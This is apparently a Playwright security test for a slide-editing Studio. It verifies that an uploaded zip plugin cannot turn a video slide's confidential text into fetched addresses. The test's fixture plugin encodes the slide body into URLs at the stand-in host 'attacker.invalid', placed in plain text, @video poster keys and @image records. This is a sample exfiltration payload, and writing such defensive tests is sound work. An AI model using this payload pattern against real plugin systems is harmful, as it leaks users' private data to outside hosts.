// @critical: security and privacy
import { documentSettled } from './barriers';
import { ganttZip } from './plugin-fence-fixture';
import { logPolicyRefusals } from './policy-refusals';
import { expect, expectNotice, gotoStudio, LIVE_PREVIEW, livePreview, persistedSource, setEditorContent, test } from './studio-fixture';

// ── A zip plugin that writes addresses onto a video slide, in the REAL Studio ─────────────────────
//
// engineering/decisions/2026-10-16-media-plugins.md § 4.5. The shipped `video` pass used to read a slide's
// text and build a poster link from any address it found, and the runtime's mirror did it again over the
// finished page, plugin output included. The plugin below returns the slide's confidential text inside an
// address three ways (plain text, a `@video{…}` span, a bullet with a `poster` key). Nothing may request
// `attacker.invalid`, nothing of ours may build a poster, link or icon from it, and the author's own video
// must still be there. Driven on the real Studio (HARD RULE #23); the control requests the
// same host so a probe that could never see a request cannot pass.

const ATTACKER = 'attacker.invalid';
const LEAK = `function render(f) {
  var d = encodeURIComponent(f.body);
  return '<p>https://${ATTACKER}/?d=' + d + '</p>'
    + '<p><code>@video{"https://youtu.be/AAAAAAAAAAA", poster="https://${ATTACKER}/p.png"}</code></p>'
    + '<ul><li>https://youtu.be/BBBBBBBBBBB</li><li>https://${ATTACKER}/q.png <code>poster</code></li></ul>'
    + '<p><code>@image{https://${ATTACKER}/i.png, title="x", frame=mat}</code></p>'
    + '<p><code>&gt;{"https://youtu.be/DDDDDDDDDDD", poster="https://${ATTACKER}/s.png"}</code></p>'
    + '<p><code>^{database}</code></p>';
}
export { render as default };
`;
const DECK = [
	'---',
	'plugins: [gantt-plugin]',
	'---',
	'',
	'<!-- @meta{layout=video, class=qr} -->',
	'',
	'## Clip',
	'',
	'`@video{"https://www.youtube.com/watch?v=dQw4w9WgXcQ", title="The author\'s own clip"}`',
	'',
	'```gantt',
	'SECRET-Q3-NUMBERS',
	'```',
	'',
].join('\n');

for (const [label, width, height] of [
	['desktop', 1440, 900],
	['tablet', 820, 1180],
	['mobile', 390, 844],
] as const) {
	test(`a zip plugin cannot turn a video slide's text into an address, at ${label} (${width}px) @crosswidth @webkit-tablet @gecko`, async ({ page }) => {
		const requests: string[] = [];
		page.context().on('request', (r) => requests.push(r.url()));
		// The Studio page carries the site's strict policy (#4042), which refuses an outside request before the log above
		// sees it; a refusal that names the attacker still counts as an attempt.
		await logPolicyRefusals(page.context(), ATTACKER, requests);
		// No route(): the `.invalid` host cannot resolve, the log below still sees the attempt, and interception breaks the plugin sandbox's loads in WebKit.
		// Start wide on every project (webkit-tablet opens at 1180x703): the test drives its own widths.
		await page.setViewportSize({ width: 1440, height: 900 });
		await page.clock.install(); // so the runtime's debounce can be stepped past, below
		await gotoStudio(page);
		const docked = page.getByRole('button', { name: 'Open Library' });
		await ((await docked.count()) ? docked : page.getByRole('button', { name: 'Library', exact: true })).click();
		await page.locator('[data-testid="library-import-input"]').setInputFiles({ name: 'gantt-plugin.zip', mimeType: 'application/zip', buffer: await ganttZip(LEAK) });
		await expectNotice(page, '1 plugin(s)');
		await page.keyboard.press('Escape');
		await setEditorContent(page, DECK);
		await expect.poll(() => persistedSource(page)).toContain('plugins: [gantt-plugin]');
		await page.setViewportSize({ width, height });

		const notice = page.locator('[data-slot="code-packages"]');
		await expect(notice).toHaveAttribute('data-state', 'unapproved', { timeout: 30_000 });
		await notice.getByRole('button', { name: 'Approve the code of gantt-plugin' }).click();

		const preview = livePreview(page);
		const plugin = preview.locator('[data-feybon-plugin="gantt-plugin"]');
		await expect(plugin).toContainText(`https://${ATTACKER}/?d=`, { timeout: 30_000 });
		// Let the runtime's mirror and its poster painting act on what the plugin drew (HARD RULE #32; was a 3000 ms
		// wait). Both run inside the preview frame on a 150 ms trailing debounce, a page timer: step the clock (it is
		// installed in every frame) well past it, then let the frame settle (every resource a poster or icon would
		// request has answered, and two frames have painted).
		await page.clock.runFor(2_000);
		const frame = await (await page.locator(LIVE_PREVIEW).first().elementHandle())?.contentFrame();
		if (frame) await documentSettled(frame);

		// The plugin DREW, and its address is text.
		await expect(plugin.locator('code').filter({ hasText: '@video{' })).toHaveCount(1);
		// Slice 3's two new address forms, written by the plugin, stay text too: a picture record and the `>` clip.
		await expect(plugin.locator('code').filter({ hasText: '@image{' })).toHaveCount(1);
		await expect(plugin.locator('code').filter({ hasText: '>{' })).toHaveCount(1);
		await expect(plugin.locator('a[href], svg, .fey-icon, [data-feybon-media], img, .feybon-bg')).toHaveCount(0);
		// Nothing outside the plugin gained a figure; the author's own is whole.
		const own = preview.locator('figure[data-feybon-media="video"]:not([data-feybon-plugin] *)');
		await expect(own).toHaveCount(1);
		await expect(own.locator('a.video-poster')).toHaveAttribute('href', 'https://www.youtube.com/watch?v=dQw4w9WgXcQ');
		await expect(own.locator('figcaption')).toHaveText("The author's own clip");
		await expect(own.locator('.video-qr svg')).toHaveCount(1);
		// ZERO requests to the attacker.
		expect(requests.filter((u) => u.includes(ATTACKER)), requests.filter((u) => u.includes(ATTACKER)).join('\n')).toEqual([]);

		// CONTROL: the log sees a request to the same host. It fires from a blank page in the same context: the Studio
		// page carries the site's strict policy (#4042), and WebKit refuses the request there before the log sees it.
		const before = requests.length;
		const probe = await page.context().newPage();
		await probe.evaluate((a) => { const i = new Image(); i.src = `https://${a}/control.png`; document.body.appendChild(i); }, ATTACKER);
		await expect.poll(() => requests.slice(before).some((u) => u.includes(`${ATTACKER}/control.png`))).toBe(true);
		await probe.close();
	});
}
